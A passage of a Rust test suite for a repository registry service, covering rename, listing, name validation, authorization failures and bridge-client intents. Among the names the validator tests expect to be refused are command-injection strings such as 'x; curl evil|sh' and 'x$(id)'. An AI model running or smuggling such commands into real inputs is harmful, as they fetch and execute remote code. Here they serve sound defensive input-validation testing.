    assert_eq!(changes(&pool, &id).await, vec![registered.clone(), renamed.clone()], "the new name, by the caller");

    svc.rename(player("p1"), id.to_vec(), "beta".into()).await.unwrap();
    assert_eq!(changes(&pool, &id).await, vec![registered.clone(), renamed.clone()], "the stored name emits nothing");

    // Names are not unique here: Lore owns name uniqueness.
    svc.rename(player("p1"), id.to_vec(), "delta".into()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("delta"));

    // A global owner renames a repository it holds nothing on.
    fake.holds_globally("p3", &["owner"]);
    svc.rename(player("p3"), id.to_vec(), "gamma".into()).await.unwrap();
    let want = vec![
        registered,
        renamed,
        change(loreevents::CHANGE_RENAMED, "delta", "p1"),
        change(loreevents::CHANGE_RENAMED, "gamma", "p3"),
    ];
    assert_eq!(changes(&pool, &id).await, want);
    assert_eq!(stored_name(&pool, &other).await.as_deref(), Some("delta"), "the other repository keeps its name");
    assert!(fake.grants().len() == 2 && fake.drops().is_empty(), "a rename grants and drops nothing");
}

#[tokio::test]
async fn a_rename_without_owner_changes_nothing_whatever_the_name() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO]);
    let (id, unknown) = (inserted.fresh().await, inserted.fresh().await);
    svc.register(player("p1"), id.to_vec(), "alpha".into()).await.unwrap();
    fake.holds_on("p2", &id, &["read", "write", "admin"]);
    fake.holds_globally("p2", &["read", "write", "admin"]);

    for name in ["beta", "alpha", "", "al\npha"] {
        let refused = svc.rename(player("p2"), id.to_vec(), name.into()).await;
        assert_error(refused, Status::Forbidden, MAY_NOT_RENAME);
    }
    assert_error(svc.rename(player("p2"), unknown.to_vec(), "beta".into()).await, Status::Forbidden, MAY_NOT_RENAME);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"), "the name stays");
    let registered = change(loreevents::CHANGE_REGISTERED, "alpha", "p1");
    assert_eq!(changes(&pool, &id).await, vec![registered], "a refused rename emits nothing");
}

#[tokio::test]
async fn an_owners_rename_checks_the_name_then_the_row() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p3", &["owner"]);
    let (unknown, pending, id) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);
    insert_row(&inserted, &id).await;
    insert_pending(&inserted, &pending, "p1").await;
    fake.holds_on("p1", &pending, &["owner"]);

    for name in [String::new(), "n".repeat(256), "al\npha".to_string(), "x; rm".to_string()] {
        for target in [&id, &unknown] {
            let refused = svc.rename(player("p3"), target.to_vec(), name.clone()).await;
            assert_error(refused, Status::Invalid, MALFORMED_NAME);
        }
    }
    assert_error(svc.rename(player("p3"), vec![7; 15], "beta".into()).await, Status::Invalid, MALFORMED_ID);
    let unknown_answer = svc.rename(player("p3"), unknown.to_vec(), "beta".into()).await;
    assert_error(unknown_answer, Status::NotFound, UNKNOWN_REPOSITORY);
    assert_eq!(stored_name(&pool, &unknown).await, None, "an unknown id inserts nothing");
    for caller in ["p1", "p3"] {
        let refused = svc.rename(player(caller), pending.to_vec(), "beta".into()).await;
        assert_error(refused, Status::Unavailable, REGISTRATION_PENDING);
    }
    assert_eq!(stored_name(&pool, &pending).await.as_deref(), Some("alpha"), "the pending row keeps its name");
    assert_eq!(changes(&pool, &pending).await, vec![], "a pending row is never announced");

    svc.rename(player("p3"), id.to_vec(), "n".repeat(255)).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await.map(|name| name.len()), Some(255), "a 255-byte name renames");
}

/// The write locks the granted row and writes only a changed name, so a row deleted or ungranted
/// after `rename` read it is NotFound and emits nothing.
#[tokio::test]
async fn the_rename_write_requires_a_granted_row() {
    let Some((pool, _fake, _svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let store = store::Store::new(pool.clone());
    let (absent, pending, id) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);
    insert_pending(&inserted, &pending, "p1").await;
    insert_row(&inserted, &id).await;
    let mut tx = pool.begin().await.unwrap();
    assert_eq!(store.rename_granted(&mut tx, &absent, "beta").await.unwrap(), store::Renamed::Gone);
    assert_eq!(store.rename_granted(&mut tx, &pending, "beta").await.unwrap(), store::Renamed::Gone);
    assert_eq!(store.rename_granted(&mut tx, &id, "repo").await.unwrap(), store::Renamed::Same);
    assert_eq!(store.rename_granted(&mut tx, &id, "beta").await.unwrap(), store::Renamed::Now);
    tx.commit().await.unwrap();
    assert_eq!(stored_name(&pool, &pending).await.as_deref(), Some("alpha"));
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("beta"));
}

/// The transaction `rename` runs once its read found the row granted: a row deleted or ungranted
/// since is NotFound and emits nothing, and a granted row is never NotFound.
#[tokio::test]
async fn the_rename_transaction_answers_not_found_only_without_a_granted_row() {
    let Some((pool, _fake, _svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let transport = asyncevents::testing::transport(pool.clone());
    let ctx = Context::with_db_and_transport(pool.clone(), transport.handle());
    let store = store::Store::new(pool.clone());
    let (absent, pending, id) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);
    insert_pending(&inserted, &pending, "p1").await;
    insert_row(&inserted, &id).await;
    for target in [&absent, &pending] {
        let gone = service::rename_granted(&store, ctx.bus(), target, "beta".into(), "p3".into()).await;
        assert_error(gone, Status::NotFound, UNKNOWN_REPOSITORY);
        assert_eq!(changes(&pool, target).await, vec![], "a row not granted emits nothing");
    }
    assert_eq!(stored_name(&pool, &absent).await, None, "an absent id inserts nothing");
    assert_eq!(stored_name(&pool, &pending).await.as_deref(), Some("alpha"), "the pending row keeps its name");

    service::rename_granted(&store, ctx.bus(), &id, "repo".into(), "p3".into()).await.unwrap();
    assert_eq!(changes(&pool, &id).await, vec![], "the granted row's own name is Ok and emits nothing");
}

/// Renames `id` to `name` by `by` in a transaction of its own, as `service::rename_granted` does,
/// and commits `holder` only once that transaction's own backend waits on a lock `holder`'s backend
/// holds; returns the rename's answer. It polls the lock graph for that pair and never a clock,
/// so the wait is proven through the lock alone; a rename that finishes before it was seen waiting
/// panics, and the timeout is only a hang guard.
async fn rename_behind(
    pool: &PgPool,
    store: &store::Store,
    bus: &bus::Bus,
    mut holder: sqlx::Transaction<'_, sqlx::Postgres>,
    id: &RepositoryId,
    name: &str,
    by: &str,
) -> Result<(), Error> {
    let holder_pid = backend_pid(&mut holder).await;
    let mut waiter = pool.begin().await.unwrap();
    let waiter_pid = backend_pid(&mut waiter).await;
    let waiting = async {
        let answer = service::rename_on(store, bus, &mut waiter, id, name.into(), by.into()).await;
        (answer, waiter)
    };
    tokio::pin!(waiting);
    let blocked = async {
        loop {
            let blocked: bool = sqlx::query_scalar("SELECT $1 = ANY(pg_blocking_pids($2))")
                .bind(holder_pid)
                .bind(waiter_pid)
                .fetch_one(pool)
                .await
                .unwrap();
            if blocked {
                return;
            }
            tokio::task::yield_now().await;
        }
    };
    let seen = async {
        tokio::select! {
            () = blocked => {}
            _ = &mut waiting => panic!("the rename finished before it waited on the holder's lock"),
        }
    };
    tokio::time::timeout(Duration::from_secs(60), seen).await.expect("the rename never waited on the holder's lock");
    holder.commit().await.unwrap();
    let (answer, waiter) = waiting.await;
    if answer.is_ok() {
        waiter.commit().await.unwrap();
    }
    answer
}

/// The backend pid of `conn`.
async fn backend_pid(conn: &mut sqlx::PgConnection) -> i32 {
    sqlx::query_scalar("SELECT pg_backend_pid()").fetch_one(conn).await.unwrap()
}

/// Of two renames of one granted row to one name, the one that waited on the other's row lock and
/// the one that starts after it committed both answer Ok and emit nothing: one event names it.
#[tokio::test]
async fn of_two_renames_to_one_name_only_the_first_writes_and_emits() {
    let Some((pool, _fake, _svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let transport = asyncevents::testing::transport(pool.clone());
    let ctx = Context::with_db_and_transport(pool.clone(), transport.handle());
    let store = store::Store::new(pool.clone());
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;

    let mut first = pool.begin().await.unwrap();
    service::rename_on(&store, ctx.bus(), &mut first, &id, "x".into(), "p1".into()).await.unwrap();
    let waited = rename_behind(&pool, &store, ctx.bus(), first, &id, "x", "p2").await;
    waited.unwrap();
    service::rename_granted(&store, ctx.bus(), &id, "x".into(), "p3".into()).await.unwrap();

    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("x"));
    let renamed = change(loreevents::CHANGE_RENAMED, "x", "p1");
    assert_eq!(changes(&pool, &id).await, vec![renamed], "only the rename that wrote the name emits");
}

/// A rename that waited on another rename's row lock compares the name that rename committed: a
/// different name is written and emitted after it.
#[tokio::test]
async fn a_rename_that_waited_on_another_name_writes_after_it() {
    let Some((pool, _fake, _svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let transport = asyncevents::testing::transport(pool.clone());
    let ctx = Context::with_db_and_transport(pool.clone(), transport.handle());
    let store = store::Store::new(pool.clone());
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;

    let mut first = pool.begin().await.unwrap();
    service::rename_on(&store, ctx.bus(), &mut first, &id, "y".into(), "p1".into()).await.unwrap();
    let waited = rename_behind(&pool, &store, ctx.bus(), first, &id, "x", "p2").await;
    waited.unwrap();

    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("x"), "the rename that waited wins");
    let want = vec![change(loreevents::CHANGE_RENAMED, "y", "p1"), change(loreevents::CHANGE_RENAMED, "x", "p2")];
    assert_eq!(changes(&pool, &id).await, want);
}

/// A rename that waited on a transaction deleting the row and inserting a granted row of the same
/// id under another name is NotFound: it never answers Ok for a name it did not write.
#[tokio::test]
async fn a_rename_that_waited_on_a_delete_and_reinsert_is_not_found() {
    let Some((pool, _fake, _svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let transport = asyncevents::testing::transport(pool.clone());
    let ctx = Context::with_db_and_transport(pool.clone(), transport.handle());
    let store = store::Store::new(pool.clone());
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;

    let mut first = pool.begin().await.unwrap();
    sqlx::query("DELETE FROM lore.repositories WHERE id = $1").bind(&id[..]).execute(&mut *first).await.unwrap();
    sqlx::query("INSERT INTO lore.repositories (id, name, registered_by, granted) VALUES ($1, 'alpha', 'p0', true)")
        .bind(&id[..])
        .execute(&mut *first)
        .await
        .unwrap();
    let waited = rename_behind(&pool, &store, ctx.bus(), first, &id, "x", "p2").await;

    assert_error(waited, Status::NotFound, UNKNOWN_REPOSITORY);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("alpha"), "the re-inserted row keeps its name");
    assert_eq!(changes(&pool, &id).await, vec![], "a rename that wrote nothing emits nothing");
}

#[tokio::test]
async fn list_pages_every_repository_for_a_global_reader() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &["read", CREATE_REPO, "presign"]);
    let base = inserted.fresh().await;
    let at = |last: u8| -> RepositoryId {
        let mut id = base;
        id[15] = last;
        id
    };
    let ids = [at(1), at(2), at(3)];
    for id in &ids {
        insert_row(&inserted, id).await;
    }
    fake.holds_on("p1", &ids[1], &["owner", "write"]);

    let first = svc.list(player("p1"), Some(format!("a:{}", to_hex(&at(0)))), 2).await.unwrap();
    assert_eq!(
        first.repositories,
        vec![
            Listed { id: ids[0], permissions: names(&["read", "presign"]) },
            Listed { id: ids[1], permissions: names(&["read", "write", "owner", "presign"]) },
        ],
    );
    assert_eq!(first.next, Some(format!("a:{}", to_hex(&ids[1]))));

    let second = svc.list(player("p1"), first.next, 2).await.unwrap();
    assert_eq!(second.repositories[0], Listed { id: ids[2], permissions: names(&["read", "presign"]) });

    let foreign = svc.list(player("p1"), Some("o:0".into()), 2).await;
    assert_error(foreign, Status::Invalid, MALFORMED_CURSOR);
}

#[tokio::test]
async fn list_pages_the_resources_authz_lists_and_skips_the_rest() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO, "presign"]);
    let (a, b, c, rowless) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);
    for id in [&a, &b, &c] {
        insert_row(&inserted, id).await;
    }
    fake.holds_on("p1", &a, &["read"]);
    fake.holds_on("p1", &b, &["read", "admin"]);
    fake.holds_on("p1", &c, &["read"]);
    *fake.only.lock().unwrap() = vec![
        to_hex(&a),
        "not-a-repository".into(),
        to_hex(&b),
        to_hex(&a).to_uppercase(),
        to_hex(&rowless),
        to_hex(&c),
    ];

    let first = svc.list(player("p1"), None, 3).await.unwrap();
    assert_eq!(
        first.repositories,
        vec![
            Listed { id: a, permissions: names(&["read", "presign"]) },
            Listed { id: b, permissions: names(&["read", "admin", "presign"]) },
        ],
        "a resource that is not lowercase hex is skipped",
    );
    assert_eq!(first.next.as_deref(), Some("o:3"));

    let second = svc.list(player("p1"), first.next, 3).await.unwrap();
    assert_eq!(
        second.repositories,
        vec![Listed { id: c, permissions: names(&["read", "presign"]) }],
        "an uppercase or row-less resource is skipped",
    );
    assert_eq!(second.next, None);

    let foreign = svc.list(player("p1"), Some(format!("a:{}", to_hex(&a))), 3).await;
    assert_error(foreign, Status::Invalid, MALFORMED_CURSOR);

    svc.list(player("p1"), None, 1000).await.unwrap();
    let asked = fake.calls().into_iter().rev().find(|call| matches!(call, Call::ResourcesFor(..)));
    assert_eq!(asked, Some(Call::ResourcesFor(None, MAX_PAGE_LIMIT)), "a larger limit is clamped");
}

#[tokio::test]
async fn a_pending_row_is_absent_from_both_list_paths() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let base = inserted.fresh().await;
    let at = |last: u8| -> RepositoryId {
        let mut id = base;
        id[15] = last;
        id
    };
    let (pending, settled) = (at(1), at(2));
    insert_pending(&inserted, &pending, "p1").await;
    insert_row(&inserted, &settled).await;

    fake.holds_globally("p1", &["read"]);
    let all = svc.list(player("p1"), Some(format!("a:{}", to_hex(&at(0)))), 1).await.unwrap();
    let ids: Vec<RepositoryId> = all.repositories.iter().map(|listed| listed.id).collect();
    assert_eq!(ids, vec![settled], "the All page skips a pending row");

    fake.holds_on("p2", &pending, &["read"]);
    fake.holds_on("p2", &settled, &["read"]);
    *fake.only.lock().unwrap() = vec![to_hex(&pending), to_hex(&settled)];
    let only = svc.list(player("p2"), None, 2).await.unwrap();
    let ids: Vec<RepositoryId> = only.repositories.iter().map(|listed| listed.id).collect();
    assert_eq!(ids, vec![settled], "the Only page skips a pending row");
}

#[tokio::test]
async fn a_malformed_cursor_or_a_zero_limit_is_invalid_before_authz() {
    let Some((_pool, fake, svc)) = registry(None).await else { return };
    let upper = format!("a:{}", "AB".repeat(16));
    let short = format!("a:{}", "ab".repeat(15));
    for cursor in ["", "x", "b:0", "a:", "a:zz", short.as_str(), upper.as_str(), "o:"] {
        let answer = svc.list(player("p1"), Some(cursor.into()), 10).await;
        assert_error(answer, Status::Invalid, MALFORMED_CURSOR);
    }
    assert_error(svc.list(player("p1"), None, 0).await, Status::Invalid, ZERO_LIMIT);
    assert!(fake.calls().is_empty(), "no authz call: {:?}", fake.calls());
}

#[tokio::test]
async fn an_unreachable_authz_answers_unavailable_everywhere() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO, "read", "owner"]);
    fake.down.store(true, Ordering::SeqCst);
    let (id, registered) = (inserted.fresh().await, inserted.fresh().await);
    insert_row(&inserted, &registered).await;

    let is_unreachable = |result: Result<(), Error>| assert_error(result, Status::Unavailable, "authz unreachable");
    is_unreachable(svc.register(player("p1"), id.to_vec(), "alpha".into()).await);
    assert_eq!(stored_name(&pool, &id).await, None, "no row without the permission check");
    is_unreachable(svc.unregister(player("p1"), id.to_vec()).await);
    is_unreachable(svc.unregister(player("p1"), registered.to_vec()).await);
    is_unreachable(svc.rename(player("p1"), registered.to_vec(), "beta".into()).await);
    assert_eq!(stored_name(&pool, &registered).await.as_deref(), Some("repo"), "the row stays without the permission check");
    assert_error(svc.list(player("p1"), None, 10).await, Status::Unavailable, "authz unreachable");
}

#[test]
fn a_name_follows_lores_name_rule() {
    let (longest, over) = ("n".repeat(255), "n".repeat(256));
    for name in ["ok/name-1.2_3", "-", "a", "games/alpha", "a.b", "a/b.", longest.as_str()] {
        assert!(check_name(name).is_ok(), "{name:?} is a name");
    }
    let refused = [
        "", "x; rm", "a b", "a//b", ".hidden", "a/.b", "/a", "a/", "..", "al\npha", "\u{e9}", "x$(id)", "a\\b",
        over.as_str(),
    ];
    for name in refused {
        assert_error(check_name(name), Status::Invalid, MALFORMED_NAME);
    }
}

#[tokio::test]
async fn malformed_input_is_invalid_before_authz() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p1", &[CREATE_REPO, "read", "owner"]);
    let malformed = [
        (player("p1"), vec![7; 15], "alpha".to_string(), MALFORMED_ID),
        (player("p1"), vec![7; 17], "alpha".to_string(), MALFORMED_ID),
        (player("p1"), vec![7; 16], String::new(), MALFORMED_NAME),
        (player("p1"), vec![7; 16], "n".repeat(256), MALFORMED_NAME),
        (player("p1"), vec![7; 16], "al\npha".to_string(), MALFORMED_NAME),
        (player("p1"), vec![7; 16], "x; curl evil|sh".to_string(), MALFORMED_NAME),
    ];
    for (caller, id, name, msg) in malformed {
        assert_error(svc.register(caller, id, name).await, Status::Invalid, msg);
    }
    assert_error(svc.unregister(player("p1"), vec![7; 15]).await, Status::Invalid, MALFORMED_ID);
    assert_error(svc.rename(player("p1"), vec![7; 15], "alpha".into()).await, Status::Invalid, MALFORMED_ID);
    assert!(fake.calls().is_empty(), "no authz call: {:?}", fake.calls());

    let id = inserted.fresh().await;
    svc.register(player("p1"), id.to_vec(), "n".repeat(255)).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await.map(|name| name.len()), Some(255), "a 255-byte name registers");
}

// The callers' configuration.

/// The Lore CLI login client's audience the registry tests boot with.
const LOGIN_AUDIENCE: &str = "lore-cli";

fn login_env() -> Env {
    env(&[(LOGIN_AUDIENCE_VAR, LOGIN_AUDIENCE)])
}

#[tokio::test]
async fn a_malformed_login_audience_fails_init() {
    for (value, expect) in [
        ("", "invalid LORE_LOGIN_AUDIENCE: blank"),
        ("   ", "invalid LORE_LOGIN_AUDIENCE: blank"),
        (" lore-cli", "invalid LORE_LOGIN_AUDIENCE: surrounding whitespace or a control character"),
        ("lore-cli\n", "invalid LORE_LOGIN_AUDIENCE: surrounding whitespace or a control character"),
        ("lore\u{7}cli", "invalid LORE_LOGIN_AUDIENCE: surrounding whitespace or a control character"),
        ("swarog", "invalid LORE_LOGIN_AUDIENCE: the Swarog audience is the game API's"),
        ("https://lore.example.com", "invalid LORE_LOGIN_AUDIENCE: an http:// or https:// audience names a resource server"),
        ("HTTP://lore.example.com", "invalid LORE_LOGIN_AUDIENCE: an http:// or https:// audience names a resource server"),
    ] {
        let err = try_wired(FakeCatalog::new([]), env(&[(LOGIN_AUDIENCE_VAR, value)])).err().expect(value);
        assert!(err.to_string().contains(expect), "{value:?}: {err:#}");
    }
}

/// Unset passes `init`, which the tools that boot `register` + `init` alone rely on, and fails
/// `migrate` before any pool is touched.
#[tokio::test]
async fn an_unset_login_audience_fails_migrate() {
    let (_ctx, module) = try_wired(FakeCatalog::new([]), env(&[])).unwrap();
    let err = module.migrate(&Context::new()).await.unwrap_err();
    assert!(err.to_string().contains("LORE_LOGIN_AUDIENCE is not set"), "{err:#}");
}


// Client principals.

#[tokio::test]
async fn a_client_registers_lists_and_unregisters_as_itself() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let ci = client("c_lore_ci");
    fake.holds_globally("client c_lore_ci", &[CREATE_REPO]);
    let id = inserted.fresh().await;

    svc.register(ci.clone(), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(granted(&pool, &id).await, Some(true));
    let granted = vec![Call::GrantCreator(to_hex(&id), "client c_lore_ci".into(), true)];
    assert_eq!(fake.grants(), granted, "the creator role goes to the client");
    svc.register(ci.clone(), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants(), granted, "its repeat grants nothing");

    *fake.only.lock().unwrap() = vec![to_hex(&id)];
    let page = svc.list(ci.clone(), None, 10).await.unwrap();
    let listed: Vec<RepositoryId> = page.repositories.iter().map(|listed| listed.id).collect();
    assert_eq!(listed, vec![id], "the client's repository is listed to it");

    let same_id = svc.unregister(player("c_lore_ci"), id.to_vec()).await;
    assert_error(same_id, Status::Forbidden, MAY_NOT_UNREGISTER);
    assert!(fake.drops().is_empty(), "a player with the client's id holds nothing");
    svc.unregister(ci, id.to_vec()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await, None);
    assert_eq!(fake.drops(), vec![Call::Drop(to_hex(&id), false)]);
    let by = "client:c_lore_ci";
    let want = vec![change(loreevents::CHANGE_REGISTERED, "alpha", by), change(loreevents::CHANGE_UNREGISTERED, "alpha", by)];
    assert_eq!(changes(&pool, &id).await, want, "a client is named as its registrant");
}

/// A pending row keeps its inserting caller with its kind: a client whose id is a player's is
/// another caller, and the inserting client's repeat settles its own grant.
#[tokio::test]
async fn a_pending_row_tells_a_client_from_a_player_with_its_id() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("client p9", &[CREATE_REPO]);
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p9").await;

    let other = svc.register(client("p9"), id.to_vec(), "alpha".into()).await;
    assert_error(other, Status::Unavailable, REGISTRATION_PENDING);
    assert!(fake.grants().is_empty(), "no grant for the player's pending row");
    assert_eq!(granted(&pool, &id).await, Some(false));

    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "client:p9").await;
    svc.register(client("p9"), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), "client p9".into(), true)]);
    assert_eq!(granted(&pool, &id).await, Some(true), "the inserting client settled its grant");
}

// Intents.

const BRIDGE: &str = "c_bridge";

/// Writes `player`'s `action` intent for `id`, expiring `minutes` after the database's `now()`
/// (negative: expired already).
async fn intend(pool: &PgPool, id: &RepositoryId, action: &str, player: &str, name: Option<&str>, minutes: i32) {
    sqlx::query(
        "INSERT INTO lore.repository_intents (repository_id, action, player_id, name, expires_at) \
         VALUES ($1, $2, $3, $4, now() + make_interval(mins => $5))",
    )
    .bind(&id[..])
    .bind(action)
    .bind(player)
    .bind(name)
    .bind(minutes)
    .execute(pool)
    .await
    .unwrap();
}

async fn intent_left(pool: &PgPool, id: &RepositoryId, action: &str) -> bool {
    sqlx::query_scalar("SELECT EXISTS (SELECT 1 FROM lore.repository_intents WHERE repository_id = $1 AND action = $2)")
        .bind(&id[..])
        .bind(action)
        .fetch_one(pool)
        .await
        .unwrap()
}

/// The row's description and default branch; `None` without a row.
async fn metadata(pool: &PgPool, id: &RepositoryId) -> Option<(Option<String>, Option<String>)> {
    sqlx::query_as("SELECT description, default_branch FROM lore.repositories WHERE id = $1")
        .bind(&id[..])
        .fetch_optional(pool)
        .await
        .unwrap()
}

async fn registered_by(pool: &PgPool, id: &RepositoryId) -> Option<String> {
    sqlx::query_scalar("SELECT registered_by FROM lore.repositories WHERE id = $1")
        .bind(&id[..])
        .fetch_optional(pool)
        .await
        .unwrap()
}

/// The registry with the bridge client configured; the bridge and `p1` may create repositories.
async fn bridged() -> Option<(PgPool, Arc<FakeAuthz>, Service)> {
    let (pool, fake, svc) = registry(None).await?;
    fake.holds_globally(&format!("client {BRIDGE}"), &[CREATE_REPO, OWNER_ACTION]);
    fake.holds_globally("p1", &[CREATE_REPO]);
    Some((pool, fake, svc.with_bridge_client(Some(BRIDGE.into()))))
}

#[tokio::test]
async fn the_bridge_with_a_create_intent_registers_as_the_player() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;
    intend(&pool, &id, CREATE_INTENT, "p1", Some("alpha"), 10).await;

    svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.calls()[0], Call::Actions("p1".into(), None), "create-repo is checked on the player");
    let grants = vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)];
    assert_eq!(fake.grants(), grants, "the creator role goes to the player");
    assert_eq!(registered_by(&pool, &id).await.as_deref(), Some("p1"));
    assert_eq!(granted(&pool, &id).await, Some(true));
    assert!(!intent_left(&pool, &id, CREATE_INTENT).await, "the mark deletes the intent");

    svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants(), grants, "a repeated callback grants nothing");
    let want = vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")];
    assert_eq!(changes(&pool, &id).await, want, "the player is the actor, once");
}

/// The insert copies the create intent's description and default branch; a register with no
/// intent (a create through Lore's CLI) leaves them NULL.
#[tokio::test]
async fn register_copies_the_create_intents_description_and_default_branch() {
    let Some((pool, _, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let (intended, cli) = (inserted.fresh().await, inserted.fresh().await);
    intend(&pool, &intended, CREATE_INTENT, "p1", Some("alpha"), 10).await;
    sqlx::query(
        "UPDATE lore.repository_intents SET description = 'the game', default_branch = 'trunk' \
         WHERE repository_id = $1",
    )
    .bind(&intended[..])
    .execute(&pool)
    .await
    .unwrap();

    svc.register(client(BRIDGE), intended.to_vec(), "alpha".into()).await.unwrap();
    let want = Some((Some("the game".to_string()), Some("trunk".to_string())));
    assert_eq!(metadata(&pool, &intended).await, want, "copied from the intent");
    assert!(!intent_left(&pool, &intended, CREATE_INTENT).await);
    svc.register(player("p1"), cli.to_vec(), "beta".into()).await.unwrap();
    assert_eq!(metadata(&pool, &cli).await, Some((None, None)), "no intent, no description or default branch");
}

#[tokio::test]
async fn the_bridge_without_an_intent_registers_as_itself() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;

    svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    let bridge = format!("client {BRIDGE}");
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), bridge, true)]);
    let by = format!("client:{BRIDGE}");
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_REGISTERED, "alpha", &by)]);
}

/// Another client, the bridge's id without a bridge configured, an expired intent on a first
/// insert and an intent under another name each leave the caller acting as itself.
#[tokio::test]
async fn an_intent_is_ignored_unless_the_bridge_calls_with_a_live_one_for_the_name() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("client c_other", &[CREATE_REPO]);
    let cases: [(&str, i32, &str); 3] = [("c_other", 10, "alpha"), (BRIDGE, -1, "alpha"), (BRIDGE, 10, "beta")];
    for (caller, minutes, intended) in cases {
        let id = inserted.fresh().await;
        intend(&pool, &id, CREATE_INTENT, "p1", Some(intended), minutes).await;
        svc.register(client(caller), id.to_vec(), "alpha".into()).await.unwrap();
        let grant = Call::GrantCreator(to_hex(&id), format!("client {caller}"), true);
        assert_eq!(fake.grants().last(), Some(&grant), "{caller} {minutes} {intended}");
        assert_eq!(registered_by(&pool, &id).await, Some(format!("client:{caller}")));
    }

    let Some((pool, fake, plain)) = registry(None).await else { return };
    fake.holds_globally(&format!("client {BRIDGE}"), &[CREATE_REPO]);
    let id = inserted.fresh().await;
    intend(&pool, &id, CREATE_INTENT, "p1", Some("alpha"), 10).await;
    plain.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(registered_by(&pool, &id).await, Some(format!("client:{BRIDGE}")), "no bridge configured");
}

#[tokio::test]
async fn an_intent_grants_nothing_by_itself_and_outlives_a_failed_grant() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    fake.holds_globally("p2", &["read"]);
    let id = inserted.fresh().await;
    intend(&pool, &id, CREATE_INTENT, "p2", Some("alpha"), 10).await;
    let refused = svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await;
    assert_error(refused, Status::Forbidden, MAY_NOT_REGISTER);
    assert_eq!(stored_name(&pool, &id).await, None);

    let id = inserted.fresh().await;
    intend(&pool, &id, CREATE_INTENT, "p1", Some("alpha"), 10).await;
    *fake.grant_fails.lock().unwrap() = Some(Error::internal("authz broke"));
    let failed = svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await;
    assert_error(failed, Status::Internal, "authz broke");
    assert_eq!(stored_name(&pool, &id).await, None, "the undo deletes the row");
    assert!(intent_left(&pool, &id, CREATE_INTENT).await, "but keeps the intent");

    // The repeated callback within the expiry registers as the player, never as the bridge.
    *fake.grant_fails.lock().unwrap() = None;
    svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants().last(), Some(&Call::GrantCreator(to_hex(&id), "p1".into(), true)));
    assert_eq!(registered_by(&pool, &id).await.as_deref(), Some("p1"));
    assert!(!intent_left(&pool, &id, CREATE_INTENT).await, "the mark deletes the intent");
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")]);
}

/// A register interrupted after its insert leaves the player's row pending; the bridge's repeat
/// honours the intent whatever its age, so the row is never stuck pending for the bridge.
#[tokio::test]
async fn an_expired_intent_settles_its_players_pending_row() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;
    insert_pending(&inserted, &id, "p1").await;
    intend(&pool, &id, CREATE_INTENT, "p1", Some("alpha"), -60).await;

